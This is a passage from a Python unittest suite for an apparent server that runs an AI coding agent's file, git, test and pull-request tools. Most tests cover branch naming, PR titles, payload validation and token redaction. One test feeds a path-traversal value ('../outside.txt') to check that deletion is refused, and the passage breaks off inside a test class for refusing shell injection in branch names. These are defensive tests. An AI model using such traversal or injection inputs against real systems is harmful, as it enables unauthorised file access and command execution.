        self.assertEqual([m for m, _ in calls if m in ("PUT", "DELETE")], [])
        self.assertFalse([u for _, u in calls if "/git/ref" in u or "/contents/" in u])
        self.assertTrue([u for m, u in calls if m == "POST" and u.endswith("/pulls")])

    def test_only_the_uncommitted_files_go_up_through_the_api(self):
        _result, calls = self._open({"a.py": "x", "b.py": "y"}, pending={"b.py"})
        puts = [u for m, u in calls if m == "PUT"]
        self.assertEqual(len(puts), 1)
        self.assertTrue(puts[0].endswith("/contents/b.py"))

    def test_the_pending_paths_are_the_modified_deleted_and_new_files(self):
        modified = srv.subprocess.CompletedProcess("c", 0, "a.py\nold.vue\n", "")
        new = srv.subprocess.CompletedProcess("c", 0, "n.py\n", "")
        with patch.object(srv, "_run", side_effect=[modified, new]):
            self.assertEqual(srv._pending_paths("processa"), {"a.py", "old.vue", "n.py"})

    def test_a_git_failure_means_nothing_is_taken_as_pending(self):
        failed = srv.subprocess.CompletedProcess("c", 128, "", "not a repo")
        with patch.object(srv, "_run", return_value=failed):
            self.assertEqual(srv._pending_paths("processa"), set())


class TestARepeatedRunIsNotStartedTwice(unittest.TestCase):
    def setUp(self):
        self.server = srv.ThreadingHTTPServer(("127.0.0.1", 0), srv.Handler)
        threading_thread = srv.threading.Thread(target=self.server.serve_forever, daemon=True)
        threading_thread.start()
        self.addCleanup(self.server.shutdown)
        self.addCleanup(self.server.server_close)
        srv._jobs.clear()

    def _post(self, payload):
        import json as _json
        import urllib.request as _request

        request = _request.Request(
            f"http://127.0.0.1:{self.server.server_address[1]}/run", data=_json.dumps(payload).encode(),
            headers={"Content-Type": "application/json"}, method="POST",
        )
        with _request.urlopen(request, timeout=10) as response:
            return response.status, _json.loads(response.read())

    def test_a_second_dispatch_with_the_same_id_is_accepted_without_a_second_run(self):
        payload = {
            "correlation_id": "corr-dup", "action": "run_tests", "target_app": "processa", "git_branch": "staging",
            "work_item_description": "d", "github_token": "t", "callback_url": "https://processa.example/cb",
        }
        started = []
        with patch.object(srv, "run_single_action_job", side_effect=lambda p: started.append(p["correlation_id"])):
            first = self._post(payload)
            srv.time.sleep(0.2)
            second = self._post(payload)
        self.assertEqual(first, (202, {"correlation_id": "corr-dup", "status": "accepted"}))
        self.assertEqual(second, first)
        self.assertEqual(started, ["corr-dup"])


class TestLastOpenPrResult(unittest.TestCase):
    def test_no_trace_entries_returns_none(self):
        self.assertIsNone(srv._last_open_pr_result([]))

    def test_no_open_pull_request_calls_returns_none(self):
        trace = [{"role": "assistant", "content": "", "tool_calls": [
            {"name": "read_file", "arguments": {}, "result": {}, "status": "Success"},
        ]}]
        self.assertIsNone(srv._last_open_pr_result(trace))

    def test_returns_the_last_call_when_called_more_than_once(self):
        trace = [
            {"role": "assistant", "content": "", "tool_calls": [
                {"name": "open_pull_request", "arguments": {}, "result": {"error": "no changes"}, "status": "Error"},
            ]},
            {"role": "assistant", "content": "", "tool_calls": [
                {"name": "write_file", "arguments": {}, "result": {}, "status": "Success"},
            ]},
            {"role": "assistant", "content": "", "tool_calls": [
                {"name": "open_pull_request", "arguments": {}, "result": {"pr_url": "https://x"}, "status": "Success"},
            ]},
        ]
        self.assertEqual(srv._last_open_pr_result(trace), {"pr_url": "https://x"})


class TestHeadBranchFor(unittest.TestCase):
    def test_deterministic_across_calls(self):
        a = srv._head_branch_for("processa", "staging", "Fix the thing.")
        b = srv._head_branch_for("processa", "staging", "Fix the thing.")
        self.assertEqual(a, b)
        self.assertTrue(a.startswith("dev-agent/"))

    def test_differs_when_any_input_differs(self):
        base = srv._head_branch_for("processa", "staging", "Fix the thing.")
        self.assertNotEqual(base, srv._head_branch_for("one_fm", "staging", "Fix the thing."))
        self.assertNotEqual(base, srv._head_branch_for("processa", "main", "Fix the thing."))
        self.assertNotEqual(base, srv._head_branch_for("processa", "staging", "Fix another thing."))


class _FakeCompletedProcess:
    def __init__(self, returncode=0, stdout="", stderr=""):
        self.returncode = returncode
        self.stdout = stdout
        self.stderr = stderr


class TestCheckoutOrCreateHeadBranch(unittest.TestCase):
    def test_head_branch_already_exists_remotely(self):
        calls = []

        def fake_run(cmd, **kwargs):
            calls.append(cmd)
            if "git remote get-url origin" in cmd:
                return _FakeCompletedProcess(0, stdout="https://github.com/o/r.git\n")
            if f"git fetch origin dev-agent/abc" in cmd:
                return _FakeCompletedProcess(0)
            if "git checkout dev-agent/abc" in cmd:
                return _FakeCompletedProcess(0)
            return _FakeCompletedProcess(0)

        with patch.object(srv, "_run", side_effect=fake_run):
            ok, err = srv._checkout_or_create_head_branch("processa", "staging", "dev-agent/abc")
        self.assertTrue(ok)
        self.assertIsNone(err)
        # Never fell through to creating/pushing a new branch off the base.
        self.assertFalse(any("git push" in c for c in calls))

    def test_head_branch_missing_creates_and_pushes(self):
        calls = []

        def fake_run(cmd, **kwargs):
            calls.append(cmd)
            if "git remote get-url origin" in cmd:
                return _FakeCompletedProcess(0, stdout="https://github.com/o/r.git\n")
            if "git fetch origin dev-agent/abc" in cmd:
                return _FakeCompletedProcess(1, stderr="couldn't find remote ref")
            return _FakeCompletedProcess(0)

        with patch.object(srv, "_run", side_effect=fake_run):
            ok, err = srv._checkout_or_create_head_branch("processa", "staging", "dev-agent/abc")
        self.assertTrue(ok)
        self.assertIsNone(err)
        self.assertTrue(any("git checkout -f -B dev-agent/abc" in c for c in calls))
        self.assertTrue(any("git push -u origin dev-agent/abc" in c for c in calls))

    def test_base_branch_fetch_failure_is_reported(self):
        def fake_run(cmd, **kwargs):
            if "git remote get-url origin" in cmd:
                return _FakeCompletedProcess(0, stdout="https://github.com/o/r.git\n")
            if "git fetch origin dev-agent/abc" in cmd:
                return _FakeCompletedProcess(1, stderr="no such ref")
            if "git fetch origin staging" in cmd:
                return _FakeCompletedProcess(1, stderr="network error")
            return _FakeCompletedProcess(0)

        with patch.object(srv, "_run", side_effect=fake_run):
            ok, err = srv._checkout_or_create_head_branch("processa", "staging", "dev-agent/abc")
        self.assertFalse(ok)
        self.assertIn("network error", err)

    def test_github_token_never_appears_in_a_reported_error(self):
        # Both fetches fail (a total auth failure, not just "branch doesn't
        # exist yet") so the function actually returns an error to check —
        # a fetch_head failure alone falls through to the base-branch path,
        # same as a genuine "branch not created yet" case would.
        with patch.dict(os.environ, {"GITHUB_TOKEN": "super-secret-token"}):
            def fake_run(cmd, **kwargs):
                if "git remote get-url origin" in cmd:
                    return _FakeCompletedProcess(0, stdout="https://github.com/o/r.git\n")
                if "git fetch origin dev-agent/abc" in cmd:
                    return _FakeCompletedProcess(1, stderr="fatal: could not read from super-secret-token@github.com")
                if "git fetch origin staging" in cmd:
                    return _FakeCompletedProcess(1, stderr="fatal: could not read from super-secret-token@github.com")
                return _FakeCompletedProcess(0)

            with patch.object(srv, "_run", side_effect=fake_run):
                ok, err = srv._checkout_or_create_head_branch("processa", "staging", "dev-agent/abc")
        self.assertFalse(ok)
        self.assertNotIn("super-secret-token", err)
        self.assertIn("***", err)


class TestValidateToolCallPayload(unittest.TestCase):
    def _payload(self, **overrides):
        payload = {
            "action": "read_file",
            "target_app": "processa",
            "git_branch": "staging",
            "work_item_description": "Fix the thing.",
            "github_token": "gh-token",
            "args": {"path": "a.py"},
        }
        payload.update(overrides)
        return payload

    def test_valid_payload_passes(self):
        self.assertIsNone(srv._validate_tool_call_payload(self._payload()))

    def test_missing_field_rejected(self):
        payload = self._payload()
        del payload["target_app"]
        self.assertIn("target_app", srv._validate_tool_call_payload(payload))

    def test_slow_action_rejected_here(self):
        error = srv._validate_tool_call_payload(self._payload(action="run_tests"))
        self.assertIn("run_tests", error)
        self.assertIn("not valid for /tool_call", error)

    def test_args_must_be_an_object(self):
        error = srv._validate_tool_call_payload(self._payload(args="not-a-dict"))
        self.assertIn("args must be an object", error)


class TestValidatePayloadActionBranch(unittest.TestCase):
    def _action_payload(self, **overrides):
        payload = {
            "correlation_id": "corr-1",
            "action": "run_tests",
            "target_app": "processa",
            "git_branch": "staging",
            "work_item_description": "Fix the thing.",
            "github_token": "gh-token",
            "callback_url": "https://processa.example.com/api/method/processa.api.agent_callback.report_result",
        }
        payload.update(overrides)
        return payload

    def test_valid_action_payload_passes(self):
        self.assertIsNone(srv._validate_payload(self._action_payload()))
        self.assertIsNone(srv._validate_payload(self._action_payload(action="open_pull_request")))

    def test_fast_action_rejected_on_run(self):
        error = srv._validate_payload(self._action_payload(action="read_file"))
        self.assertIn("not valid for /run", error)

    def test_missing_field_rejected(self):
        payload = self._action_payload()
        del payload["github_token"]
        self.assertIn("github_token", srv._validate_payload(payload))

    def test_does_not_require_agent_config_or_tools(self):
        payload = self._action_payload()
        self.assertNotIn("agent_config", payload)
        self.assertNotIn("tools", payload)
        self.assertIsNone(srv._validate_payload(payload))


class TestTimings(unittest.TestCase):
    def test_a_span_adds_up_across_uses_and_the_report_has_a_total(self):
        timings = srv._Timings()
        with timings.span("git"):
            time.sleep(0.01)
        with timings.span("git"):
            time.sleep(0.01)
        report = timings.report()
        self.assertGreaterEqual(report["git"], 20)
        self.assertGreaterEqual(report["total"], report["git"])

    def test_a_span_is_recorded_when_its_work_raises(self):
        timings = srv._Timings()
        with self.assertRaises(ValueError):
            with timings.span("tool"):
                raise ValueError("boom")
        self.assertIn("tool", timings.ms)


class TestHandleToolCall(unittest.TestCase):
    def setUp(self):
        # A fresh BENCH_DIR per test (not a shared /tmp root) with a real
        # apps/processa directory — no symlink needed, and no risk of one
        # test's directory colliding with another's.
        self.bench_dir = os.path.realpath(tempfile.mkdtemp())
        self.app_dir = os.path.join(self.bench_dir, "apps", "processa")
        os.makedirs(self.app_dir)
        self.bench_dir_patch = patch.object(srv, "BENCH_DIR", self.bench_dir)
        self.bench_dir_patch.start()

    def tearDown(self):
        self.bench_dir_patch.stop()
        shutil.rmtree(self.bench_dir, ignore_errors=True)

    def _payload(self, action, args):
        return {
            "action": action, "target_app": "processa", "git_branch": "staging",
            "work_item_description": "Fix the thing.", "args": args, "github_token": "gh-token",
        }

    def test_checkout_failure_short_circuits_before_touching_files(self):
        with patch.object(srv, "_checkout_or_create_head_branch", return_value=(False, "branch trouble")):
            result = srv._handle_tool_call(self._payload("read_file", {"path": "a.py"}))
        self.assertEqual(result, {"error": "branch trouble"})

    def test_read_file_after_successful_checkout(self):
        with open(os.path.join(self.app_dir, "a.py"), "w") as fh:
            fh.write("hello")
        with patch.object(srv, "_checkout_or_create_head_branch", return_value=(True, None)):
            result = srv._handle_tool_call(self._payload("read_file", {"path": "a.py"}))
        self.assertEqual(result, {"found": True, "content": "hello"})

    def test_write_file_commits_and_pushes_on_success(self):
        with patch.object(srv, "_checkout_or_create_head_branch", return_value=(True, None)), patch.object(
            srv, "_commit_and_push", return_value=(True, None)
        ) as mock_commit:
            result = srv._handle_tool_call(self._payload("write_file", {"path": "a.py", "content": "x"}))
        self.assertEqual(result, {"written": True, "path": "a.py"})
        mock_commit.assert_called_once()

    def test_a_write_reports_git_and_tool_time(self):
        timings = srv._Timings()
        with patch.object(srv, "_checkout_or_create_head_branch", return_value=(True, None)), patch.object(
            srv, "_commit_and_push", return_value=(True, None)
        ):
            srv._handle_tool_call(self._payload("write_file", {"path": "a.py", "content": "x"}), timings)
        self.assertEqual(sorted(timings.ms), ["git", "tool"])

    def test_a_read_reports_tool_time_and_no_commit_time(self):
        with open(os.path.join(self.app_dir, "a.py"), "w") as fh:
            fh.write("hello")
        timings = srv._Timings()
        with patch.object(srv, "_checkout_or_create_head_branch", return_value=(True, None)):
            srv._handle_tool_call(self._payload("read_file", {"path": "a.py"}), timings)
        self.assertEqual(sorted(timings.ms), ["git", "tool"])

    def test_a_bench_path_from_search_frontend_reads_the_app_file(self):
        os.makedirs(os.path.join(self.app_dir, "frontend", "src"))
        with open(os.path.join(self.app_dir, "frontend", "src", "a.vue"), "w") as fh:
            fh.write("hello")
        with patch.object(srv, "_checkout_or_create_head_branch", return_value=(True, None)):
            result = srv._handle_tool_call(self._payload("read_file", {"path": "processa/frontend/src/a.vue"}))
        self.assertTrue(result["found"])
        self.assertIn("hello", result["content"])

    def test_a_path_inside_the_apps_own_package_is_left_alone(self):
        os.makedirs(os.path.join(self.app_dir, "processa", "api"))
        os.makedirs(os.path.join(self.app_dir, "api"))
        with open(os.path.join(self.app_dir, "processa", "api", "x.py"), "w") as fh:
            fh.write("package")
        with patch.object(srv, "_checkout_or_create_head_branch", return_value=(True, None)):
            result = srv._handle_tool_call(self._payload("read_file", {"path": "processa/api/x.py"}))
        self.assertIn("package", result["content"])

    def test_bench_paths_reach_delete_and_list_with_the_app_path(self):
        os.makedirs(os.path.join(self.app_dir, "frontend", "src"))
        with open(os.path.join(self.app_dir, "frontend", "src", "old.vue"), "w") as fh:
            fh.write("x")
        with patch.object(srv, "_checkout_or_create_head_branch", return_value=(True, None)), patch.object(
            srv, "_commit_and_push", return_value=(True, None)
        ) as mock_commit:
            listed = srv._handle_tool_call(self._payload("list_files", {"path_prefix": "processa/frontend"}))
            deleted = srv._handle_tool_call(self._payload("delete_file", {"path": "processa/frontend/src/old.vue"}))
        self.assertEqual(listed["files"], ["frontend/src/old.vue"])
        self.assertEqual(deleted, {"deleted": True, "path": "frontend/src/old.vue"})
        self.assertEqual(mock_commit.call_args[0][2], "frontend/src/old.vue")

    def test_write_file_surfaces_a_commit_error_without_failing_the_write(self):
        with patch.object(srv, "_checkout_or_create_head_branch", return_value=(True, None)), patch.object(
            srv, "_commit_and_push", return_value=(False, "push rejected")
        ):
            result = srv._handle_tool_call(self._payload("write_file", {"path": "a.py", "content": "x"}))
        self.assertTrue(result["written"])
        self.assertEqual(result["commit_error"], "push rejected")

    def test_unknown_action_is_a_structured_error(self):
        with patch.object(srv, "_checkout_or_create_head_branch", return_value=(True, None)):
            result = srv._handle_tool_call(self._payload("delete_everything", {}))
        self.assertIn("error", result)

    def test_delete_file_removes_the_file_and_commits_the_deletion(self):
        target = os.path.join(self.app_dir, "old.vue")
        with open(target, "w") as fh:
            fh.write("<template/>")
        with patch.object(srv, "_checkout_or_create_head_branch", return_value=(True, None)), patch.object(
            srv, "_commit_and_push", return_value=(True, None)
        ) as mock_commit:
            result = srv._handle_tool_call(self._payload("delete_file", {"path": "old.vue"}))
        self.assertEqual(result, {"deleted": True, "path": "old.vue"})
        self.assertFalse(os.path.exists(target))
        self.assertEqual(mock_commit.call_args.args[2], "old.vue")
        self.assertIn("delete_file via", mock_commit.call_args.args[3])

    def test_delete_file_refuses_a_directory_a_missing_file_and_a_path_out_of_the_app(self):
        os.makedirs(os.path.join(self.app_dir, "frontend"))
        with patch.object(srv, "_checkout_or_create_head_branch", return_value=(True, None)), patch.object(
            srv, "_commit_and_push", return_value=(True, None)
        ) as mock_commit:
            for path in ("frontend", "missing.vue", "../outside.txt"):
                self.assertIn("error", srv._handle_tool_call(self._payload("delete_file", {"path": path})))
        self.assertTrue(os.path.isdir(os.path.join(self.app_dir, "frontend")))
        mock_commit.assert_not_called()

    def test_git_add_on_a_deleted_path_stages_the_deletion(self):
        """_commit_and_push runs `git add -- <path>`; for a removed file that must record the removal."""
        repo = os.path.realpath(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, repo, True)

        def run(cmd):
            return srv._run(f"cd {repo} && {cmd}")

        run("git init -q && git -c user.email=t@t -c user.name=t commit -q --allow-empty -m init")
        with open(os.path.join(repo, "old.vue"), "w") as fh:
            fh.write("x")
        run("git add old.vue && git -c user.email=t@t -c user.name=t commit -q -m add")
        self.assertTrue(srv._tool_delete_file(repo, {"path": "old.vue"})["deleted"])
        run("git add -- old.vue && git -c user.email=t@t -c user.name=t commit -q -m delete")
        self.assertEqual(run("git ls-files old.vue").stdout.strip(), "")
        self.assertIn("D\told.vue", run("git show --name-status --format= HEAD").stdout)


if __name__ == "__main__":
    unittest.main()


class TestHeadBranchForWorkItemId(unittest.TestCase):
    def test_work_item_id_becomes_the_branch(self):
        self.assertEqual(srv._head_branch_for("processa", "staging", "Fix the thing.", "WI-002322"), "WI-002322")

    def test_same_work_item_converges_regardless_of_description(self):
        a = srv._head_branch_for("processa", "staging", "Fix the thing.", "WI-002322")
        b = srv._head_branch_for("processa", "staging", "Fix the thing, reworded.", "WI-002322")
        self.assertEqual(a, b)

    def test_unsafe_characters_are_sanitised_not_rejected(self):
        self.assertEqual(srv._head_branch_for("a", "b", "c", " WI 002322 (rev 2)~ "), "WI-002322-rev-2")

    def test_blank_or_unusable_id_falls_back_to_the_hash(self):
        hashed = srv._head_branch_for("processa", "staging", "Fix the thing.")
        for unusable in ("", None, "~~~", " / "):
            self.assertEqual(srv._head_branch_for("processa", "staging", "Fix the thing.", unusable), hashed)


class TestWorkItemIdThreading(unittest.TestCase):
    def test_tool_call_uses_the_work_item_id_for_its_branch(self):
        payload = {
            "action": "list_files", "target_app": "processa", "git_branch": "staging",
            "work_item_description": "Fix the thing.", "work_item_id": "WI-002322",
            "args": {}, "github_token": "gh-token",
        }
        with patch.object(srv, "_checkout_or_create_head_branch", return_value=(False, "stop here")) as checkout:
            srv._handle_tool_call(payload)
        checkout.assert_called_once_with("processa", "staging", "WI-002322")

    def test_open_pull_request_passes_the_work_item_id_to_open_pr(self):
        run_ctx = {
            "git_branch": "staging", "work_item_description": "Fix it.", "work_item_id": "WI-002322",
            "github_token": "gh-token", "correlation_id": "corr-1",
        }
        with patch.object(srv, "_collect_changed_files", return_value={"a.py": "x"}), patch.object(
            srv, "_run_tests", return_value=(True, "", "", [])
        ), patch.object(srv, "_open_pr", return_value=("https://github.com/x/y/pull/1", None)) as open_pr:
            srv._tool_open_pull_request("processa", {"summary": "did it"}, run_ctx)
        self.assertEqual(open_pr.call_args.kwargs["work_item_id"], "WI-002322")

    def test_open_pr_puts_the_work_item_id_on_branch_title_and_body(self):
        sent = []

        def fake_request(method, url, token, ok=(200,), json_body=None):
            sent.append((method, url, json_body))
            if method == "GET" and "/git/ref/heads/" in url:
                return {"object": {"sha": "base-sha"}}
            if method == "POST" and url.endswith("/pulls"):
                return {"html_url": "https://github.com/ONE-F-M/processa/pull/9", "number": 9}
            return {}

        with patch.object(srv, "_repo_for_local_clone", return_value="ONE-F-M/processa"), patch.object(
            srv, "_github_request", side_effect=fake_request
        ), patch.object(srv, "_pending_paths", return_value={"a.py"}):
            pr_url, err = srv._open_pr(
                "processa", "staging", "Fix the thing.", {"a.py": "x"}, "gh-token", "corr-1", "changed a.py",
                work_item_id="WI-002322",
            )
        self.assertIsNone(err)
        self.assertEqual(pr_url, "https://github.com/ONE-F-M/processa/pull/9")
        ref = next(b for m, u, b in sent if m == "POST" and u.endswith("/git/refs"))
        self.assertEqual(ref["ref"], "refs/heads/WI-002322")
        pr = next(b for m, u, b in sent if m == "POST" and u.endswith("/pulls"))
        self.assertEqual(pr["head"], "WI-002322")
        self.assertTrue(pr["title"].startswith("feat: "))
        self.assertNotIn("WI-002322", pr["title"])
        self.assertIn("Work Item: **WI-002322**", pr["body"])

    def test_without_a_work_item_id_nothing_changes(self):
        """The hashed branch and the old title survive for callers that send no id."""
        sent = []

        def fake_request(method, url, token, ok=(200,), json_body=None):
            sent.append((method, url, json_body))
            if method == "GET" and "/git/ref/heads/" in url:
                return {"object": {"sha": "base-sha"}}
            if method == "POST" and url.endswith("/pulls"):
                return {"html_url": "https://github.com/ONE-F-M/processa/pull/9", "number": 9}
            return {}

        with patch.object(srv, "_repo_for_local_clone", return_value="ONE-F-M/processa"), patch.object(
            srv, "_github_request", side_effect=fake_request
        ):
            srv._open_pr("processa", "staging", "Fix the thing.", {"a.py": "x"}, "gh-token", "corr-1", "r")
        pr = next(b for m, u, b in sent if m == "POST" and u.endswith("/pulls"))
        self.assertEqual(pr["head"], srv._head_branch_for("processa", "staging", "Fix the thing."))
        self.assertTrue(pr["title"].startswith("feat: "))
        self.assertNotIn("Work Item:", pr["body"])

class TestPrTestingSection(unittest.TestCase):
    def _open(self, **kwargs):
        sent = []

        def fake_request(method, url, token, ok=(200,), json_body=None):
            sent.append((method, url, json_body))
            if method == "GET" and "/git/ref/heads/" in url:
                return {"object": {"sha": "base-sha"}}
            if method == "POST" and url.endswith("/pulls"):
                return {"html_url": "https://github.com/ONE-F-M/processa/pull/9", "number": 9}
            return {}

        with patch.object(srv, "_repo_for_local_clone", return_value="ONE-F-M/processa"), patch.object(
            srv, "_github_request", side_effect=fake_request
        ), patch.object(srv, "_pending_paths", return_value={"a.py"}):
            _url, err = srv._open_pr(
                "processa", "staging", "Fix the thing.", {"a.py": "x"}, "gh-token", "corr-1", "changed a.py",
                work_item_id="WI-1", **kwargs,
            )
        self.assertIsNone(err)
        return next(b for m, u, b in sent if m == "POST" and u.endswith("/pulls"))

    def test_failing_tests_are_listed_and_the_title_has_no_warning(self):
        pr = self._open(
            tests_passed=False, failing_tests=["test_b (m.B)"], stderr_tail="Traceback boom",
            stdout="Test modules run: m.a, m.b\nFAIL: test_b (m.B)\n",
        )
        self.assertIn("Tests failed:", pr["body"])
        self.assertIn("- test_b (m.B)", pr["body"])
        self.assertIn("Traceback boom", pr["body"])
        self.assertNotIn("Tests failed", pr["title"])
        self.assertNotIn("\u26a0", pr["title"])
        self.assertNotIn("\u26a0", pr["body"])

    def test_passing_tests_say_which_modules_ran_and_that_they_passed(self):
        pr = self._open(tests_passed=True, failing_tests=[], stdout="Test modules run: m.a, m.b\nOK\n")
        self.assertIn("Tests passed.", pr["body"])
        self.assertIn("Test modules run: m.a, m.b", pr["body"])

    def test_no_tests_ran_is_not_reported_as_passed(self):
        pr = self._open(
            tests_passed=None, failing_tests=[],
            stdout="No test file matches the changed files, so no tests ran.",
        )
        self.assertIn("Tests: none ran for the changed files", pr["body"])
        self.assertNotIn("Tests passed", pr["body"])
        self.assertNotIn("Tests failed", pr["body"])

    def test_a_tool_run_tests_with_no_matching_test_file_says_not_run(self):
        with patch.object(srv, "_tests_for_tree", return_value=(None, "no tests ran", "", [])):
            result = srv._tool_run_tests("processa", {}, "staging")
        self.assertEqual((result["passed"], result["test_outcome"]), (None, "not_run"))

    def test_the_test_status_tells_passed_failed_and_not_run_apart(self):
        self.assertEqual(
            [srv._tests_status(v) for v in (True, False, None)], ["tests_passed", "tests_failed", "tests_not_run"],
        )
        self.assertEqual([srv._test_outcome(v) for v in (True, False, None)], ["passed", "failed", "not_run"])

    def test_open_pull_request_passes_failing_tests_and_stdout_to_open_pr(self):
        run_ctx = {
            "git_branch": "staging", "work_item_description": "Fix it.", "work_item_id": "WI-1",
            "github_token": "gh-token", "correlation_id": "corr-1",
        }
        with patch.object(srv, "_collect_changed_files", return_value={"a.py": "x"}), patch.object(
            srv, "_tests_for_tree", return_value=(False, "Test modules run: m.a\n", "err", ["test_b (m.B)"])
        ), patch.object(srv, "_open_pr", return_value=("https://github.com/x/y/pull/1", None)) as open_pr:
            srv._tool_open_pull_request("processa", {"summary": "s"}, run_ctx)
        self.assertEqual(open_pr.call_args.kwargs["failing_tests"], ["test_b (m.B)"])
        self.assertEqual(open_pr.call_args.kwargs["stdout"], "Test modules run: m.a\n")


class TestPrTitle(unittest.TestCase):
    def test_the_7472_text_gives_the_description_as_subject_with_no_id_link_or_label(self):
        title = "WI-004230: Work Item: WI-004230\nhttps://example.com/app/work-item/WI-004230"
        self.assertEqual(
            srv._pr_title(title, "fix", "WI-004230", "Stop the report crashing on empty rows.\nMore detail."),
            "fix: Stop the report crashing on empty rows.",
        )

    def test_a_given_title_is_kept_in_type_scope_subject_form(self):
        self.assertEqual(
            srv._pr_title("feat(WI-1): Add the export", "fix", "WI-1", "ignored"), "feat: Add the export",
        )
        self.assertEqual(srv._pr_title("Add the export", None, "WI-1", ""), "feat: Add the export")

    def test_a_long_emoji_title_is_one_short_line_with_no_id(self):
        import unicodedata

        title = "\u26a0\ufe0f \U0001F680 WI-004230 " + "very long subject " * 20 + "\nsecond line"
        result = srv._pr_title(title, "fix", "WI-004230", "")
        self.assertLessEqual(len(result), 100)
        self.assertTrue(result.startswith("fix: very long subject"))
        self.assertNotIn("\n", result)
        self.assertEqual(result.count("WI-004230"), 0)
        self.assertFalse([c for c in result if unicodedata.category(c) == "So" or c == "\ufe0f"])

    def test_the_type_is_fix_only_when_asked_for_fix_otherwise_feat(self):
        self.assertTrue(srv._pr_title("Thing", "fix", "WI-1", "").startswith("fix: "))
        self.assertTrue(srv._pr_title("Thing", "feat", "WI-1", "").startswith("feat: "))
        self.assertTrue(srv._pr_title("Thing", "Bug", "WI-1", "").startswith("feat: "))
        self.assertTrue(srv._pr_title("Thing", None, "WI-1", "").startswith("feat: "))
        self.assertTrue(srv._pr_title("feat: Thing", "fix", "WI-1", "").startswith("feat: "))

    def test_open_pull_request_passes_the_title_and_type_to_open_pr(self):
        run_ctx = {
            "git_branch": "staging", "work_item_description": "Fix it.", "work_item_id": "WI-1",
            "github_token": "gh-token", "correlation_id": "corr-1",
        }
        with patch.object(srv, "_collect_changed_files", return_value={"a.py": "x"}), patch.object(
            srv, "_run_tests", return_value=(True, "", "", [])
        ), patch.object(srv, "_open_pr", return_value=("https://github.com/x/y/pull/1", None)) as open_pr:
            srv._tool_open_pull_request("processa", {"summary": "s", "title": "Fix it", "type": "fix"}, run_ctx)
        self.assertEqual((open_pr.call_args.kwargs["title"], open_pr.call_args.kwargs["pr_type"]), ("Fix it", "fix"))


class TestHungCommandsReadAsFailures(unittest.TestCase):
    def test_run_turns_a_timeout_into_a_failed_result(self):
        boom = srv.subprocess.TimeoutExpired(cmd="yarn build", timeout=900, output=b"partial out", stderr=b"")
        with patch.object(srv.subprocess, "run", side_effect=boom):
            result = srv._run("cd /x && yarn build", timeout=900)
        self.assertEqual(result.returncode, 124)
        self.assertIn("partial out", result.stdout)
        self.assertIn("timed out after 900s", result.stderr)
        self.assertIn("yarn build", result.stderr)

    def test_mobile_tests_report_a_hung_build_instead_of_raising(self):
        hung = srv.subprocess.CompletedProcess("yarn build", 124, "", "timed out after 900s: yarn build")
        with patch.object(srv, "_run", return_value=hung) as run:
            passed, stdout, stderr, failing_tests = srv._run_tests("mobile_app_ionic")
        self.assertFalse(passed)
        self.assertEqual(failing_tests, [])
        self.assertIn("timed out after 900s", stderr)
        run.assert_called_once()  # a hung build never reaches the unit tests

    def test_an_escaping_exception_still_marks_the_job_failed_and_calls_back(self):
        payload = {"correlation_id": "corr-9", "callback_url": "https://processa.example.com/cb"}

        def job(_payload):
            raise RuntimeError("something nobody anticipated")

        with patch.object(srv, "_set_status") as set_status, patch.object(srv, "_post_callback") as post:
            srv._report_unexpected_failure(job, payload)
        set_status.assert_called_once()
        self.assertEqual(set_status.call_args.kwargs["state"], "failed")
        self.assertIn("RuntimeError", set_status.call_args.kwargs["error"])
        post.assert_called_once()
        url, body = post.call_args.args
        self.assertEqual(url, "https://processa.example.com/cb")
        self.assertEqual(body["correlation_id"], "corr-9")
        self.assertEqual(body["status"], "failed")
        self.assertIn("something nobody anticipated", body["error"])

    def test_a_job_that_finishes_normally_reports_nothing_extra(self):
        with patch.object(srv, "_set_status") as set_status, patch.object(srv, "_post_callback") as post:
            srv._report_unexpected_failure(lambda p: None, {"correlation_id": "corr-9"})
        set_status.assert_not_called()
        post.assert_not_called()

class TestCollectChangedFilesSeesCommittedEdits(unittest.TestCase):
    """The fast tools commit every edit as it happens, so by the time
    open_pull_request looks, `git diff HEAD` is empty — the change lives in
    the branch's own commits."""

    def setUp(self):
        self.bench_dir = os.path.realpath(tempfile.mkdtemp())
        self.app_dir = os.path.join(self.bench_dir, "apps", "processa")
        os.makedirs(os.path.join(self.app_dir, "frontend"))
        for name in ("committed.vue", "pending.py", "both.js"):
            with open(os.path.join(self.app_dir, "frontend", name), "w") as fh:
                fh.write(f"content of {name}")
        self.bench_dir_patch = patch.object(srv, "BENCH_DIR", self.bench_dir)
        self.bench_dir_patch.start()

    def tearDown(self):
        self.bench_dir_patch.stop()
        shutil.rmtree(self.bench_dir, ignore_errors=True)

    @staticmethod
    def _fake_run(cmd, **kwargs):
        if "git diff --name-only origin/staging...HEAD" in cmd:
            return _FakeCompletedProcess(0, "frontend/committed.vue\nfrontend/both.js\n", "")
        if "git diff --name-only HEAD" in cmd:
            return _FakeCompletedProcess(0, "frontend/pending.py\nfrontend/both.js\n", "")
        raise AssertionError(cmd)

    def test_committed_and_pending_changes_are_both_collected_once(self):
        with patch.object(srv, "_run", side_effect=self._fake_run):
            files = srv._collect_changed_files("processa", "staging")
        self.assertEqual(sorted(files), ["frontend/both.js", "frontend/committed.vue", "frontend/pending.py"])
        self.assertEqual(files["frontend/committed.vue"], "content of committed.vue")

    def test_without_a_base_branch_only_pending_changes_are_collected(self):
        with patch.object(srv, "_run", side_effect=self._fake_run):
            files = srv._collect_changed_files("processa")
        self.assertEqual(sorted(files), ["frontend/both.js", "frontend/pending.py"])

    def test_open_pull_request_diffs_against_the_run_base_branch(self):
        run_ctx = {"git_branch": "staging", "work_item_description": "Fix it.",
                   "github_token": "gh-token", "correlation_id": "corr-1"}
        with patch.object(srv, "_collect_changed_files", return_value={}) as collect, patch.object(
            srv, "_run_tests"
        ), patch.object(srv, "_open_pr"):
            srv._tool_open_pull_request("processa", {"summary": "s"}, run_ctx)
        collect.assert_called_once_with("processa", "staging")


class TestShellIdentifiersAreValidated(unittest.TestCase):
    """target_app and git_branch reach `subprocess.run(..., shell=True)`, so a
    value carrying shell metacharacters must be refused before anything runs."""

    def _tool_call(self, **over):
        payload = {"action": "list_files", "target_app": "processa", "git_branch": "staging",
                   "work_item_description": "Fix it.", "github_token": "gh-token"}
        payload.update(over)
        return payload

    def test_a_clean_payload_still_passes(self):
        self.assertIsNone(srv._validate_tool_call_payload(self._tool_call()))
        self.assertIsNone(srv._validate_payload(_valid_payload()))

    def test_command_injection_in_git_branch_is_refused(self):
